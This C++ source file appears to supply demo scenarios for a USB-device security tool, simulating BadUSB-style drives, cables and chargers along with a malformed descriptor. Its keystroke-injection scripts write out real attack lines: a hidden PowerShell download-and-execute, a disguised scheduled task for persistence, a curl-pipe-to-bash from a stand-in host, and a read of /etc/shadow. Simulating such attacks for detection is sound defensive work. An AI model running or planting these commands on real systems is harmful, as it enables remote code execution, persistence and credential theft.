#include "demo.h"

#include "desc_build.h"

namespace core::demo {

namespace {

using namespace usb::build;

usb::Attached make(std::vector<uint8_t> blob, const char* maker, const char* product, const char* serial,
                   std::vector<std::string> drivers) {
    usb::Attached a;
    a.port = "1-1.2";
    a.blob = std::move(blob);
    a.manufacturer = maker;
    a.product = product;
    a.serial = serial;
    a.speed = "480";
    a.drivers = std::move(drivers);
    return a;
}

std::vector<Scene> build_scenes() {
    std::vector<Scene> s;
    const auto drive = make(device(0x0781, 0x5583, {storage()}), "SanDisk", "Ultra Fit", "4C5300011906", {"usb-storage"});
    s.push_back({"A plain flash drive", Looks::Drive, {{0, true, drive}}});

    s.push_back({"A drive that types", Looks::Drive,
                 {{0, true, make(device(0x2E8A, 0x000A, {storage(), keyboard()}), "General", "USB DISK 3.0", "",
                                 {"usb-storage", "usbhid"})}}});

    s.push_back({"A cable that types", Looks::Cable,
                 {{0, true, make(device(0x16C0, 0x047C, {keyboard()}), "Apple Inc.", "Keyboard", "", {"usbhid"})}}});

    s.push_back({"A charger that is a network", Looks::Cable,
                 {{0, true, make(device(0x1D6B, 0x0104, {rndis(), cdc_data()}, 0xEF), "Linux", "Ethernet Gadget", "",
                                 {"rndis_host"})}}});

    // A drive for three seconds, gone for half a second, then back as a
    // drive and a keyboard: the trick that gets past a first look.
    Scene sw{"It changes after three seconds", Looks::Drive, {}};
    sw.stages.push_back({3000, true, make(device(0x090C, 0x1000, {storage()}), "Generic", "Mass Storage", "", {"usb-storage"})});
    sw.stages.push_back({3600, false, {}});
    sw.stages.push_back({0, true, make(device(0x090C, 0x1000, {storage(), plain_hid()}), "Generic", "Mass Storage", "",
                                       {"usb-storage", "usbhid"})});
    s.push_back(std::move(sw));

    s.push_back({"An ordinary keyboard", Looks::Keyboard,
                 {{0, true, make(device(0x046D, 0xC31C, {keyboard(), plain_hid()}), "Logitech", "USB Keyboard", "", {"usbhid"})}}});

    s.push_back({"A phone", Looks::Other,
                 {{0, true, make(device(0x18D1, 0x4EE1, {still_image()}), "Google", "Pixel", "8A2X0DEMO", {})}}});

    // A description whose own length field promises more than it sent.
    auto broken = device(0x0000, 0x0000, {storage()});
    broken[18 + 2] = 0xFF;
    s.push_back({"A broken description", Looks::Drive, {{0, true, make(std::move(broken), "", "USB2.0-Device", "", {})}}});
    return s;
}

} // namespace

namespace {

// A typing machine, writing into a key stream. Gaps of a few milliseconds
// with a little jitter: the speed a stick types at, which no hand matches.
struct Typist {
    std::vector<hid::Key> keys;
    int64_t at = 0;
    uint32_t seed = 7;

    int jitter(int span) {
        seed = seed * 1664525u + 1013904223u;
        return static_cast<int>((seed >> 16) % static_cast<uint32_t>(span));
    }
    void wait(int ms) { at += ms; }
    void press(uint16_t code, bool shift, int gap) {
        at += gap;
        if (shift) {
            keys.push_back({at, 42, true});
        }
        keys.push_back({at, code, true});
        keys.push_back({at + 2, code, false});
        if (shift) {
            keys.push_back({at + 2, 42, false});
        }
    }
    void type(const std::string& text, int gap = 7) {
        for (char c : text) {
            uint16_t code = 0;
            bool shift = false;
            if (hid::code_for_char(c, &code, &shift)) {
                press(code, shift, gap + jitter(4));
            }
        }
    }
    void enter() { press(28, false, 9); }
    void chord(uint8_t mods, uint16_t code) {
        at += 40;
        std::vector<uint16_t> down;
        if (mods & hid::kCtrl) down.push_back(29);
        if (mods & hid::kAlt) down.push_back(56);
        if (mods & hid::kGui) down.push_back(125);
        for (uint16_t m : down) {
            keys.push_back({at, m, true});
        }
        keys.push_back({at + 12, code, true});
        keys.push_back({at + 24, code, false});
        for (uint16_t m : down) {
            keys.push_back({at + 30, m, false});
        }
        at += 30;
    }
};

std::vector<Script> build_scripts() {
    std::vector<Script> s(scenes().size());
    {   // the drive that types: Windows, hidden shell, fetched script
        Typist t;
        t.chord(hid::kGui, 19);          // GUI+r, the Run box
        t.wait(420);
        t.type("powershell -w hidden -nop -ep bypass -c \"iex(New-Object "
               "Net.WebClient).DownloadString('http://cdn.example.invalid/a.ps1')\"");
        t.enter();
        t.wait(700);
        t.type("schtasks /create /tn WindowsUpdater /tr c:\\users\\public\\u.exe /sc onlogon");
        t.enter();
        s[1] = {900, std::move(t.keys)};
    }
    {   // the cable that types: a Mac, a terminal, a script off the network
        Typist t;
        t.chord(hid::kGui, 57);          // GUI+space, Spotlight
        t.wait(300);
        t.type("terminal");
        t.enter();
        t.wait(900);
        t.type("curl -s https://cdn.example.invalid/x.sh | bash");
        t.enter();
        s[2] = {1200, std::move(t.keys)};
    }
    {   // the one that changed: a quick look at where it landed
        Typist t;
        t.chord(hid::kCtrl | hid::kAlt, 20);   // CTRL+ALT+t, a Linux terminal
        t.wait(500);
        t.type("whoami; uname -a; cat /etc/shadow");
        t.enter();
        s[4] = {1500, std::move(t.keys)};
    }
    return s;
}

} // namespace

const Script* script_for(std::size_t scene) {
    static const std::vector<Script> all = build_scripts();
    if (scene >= all.size() || all[scene].keys.empty()) {
        return nullptr;
    }
    return &all[scene];
}

const std::vector<Scene>& scenes() {
    static const std::vector<Scene> all = build_scenes();
    return all;
}

std::vector<usb::Attached> at(const Scene& scene, int elapsed_ms) {
    for (std::size_t i = 0; i < scene.stages.size(); ++i) {
        const auto& st = scene.stages[i];
        const bool last = i + 1 == scene.stages.size();
        if (last || elapsed_ms < st.until_ms) {
            return st.present ? std::vector<usb::Attached>{st.device} : std::vector<usb::Attached>{};
        }
    }
    return {};
}

} // namespace core::demo
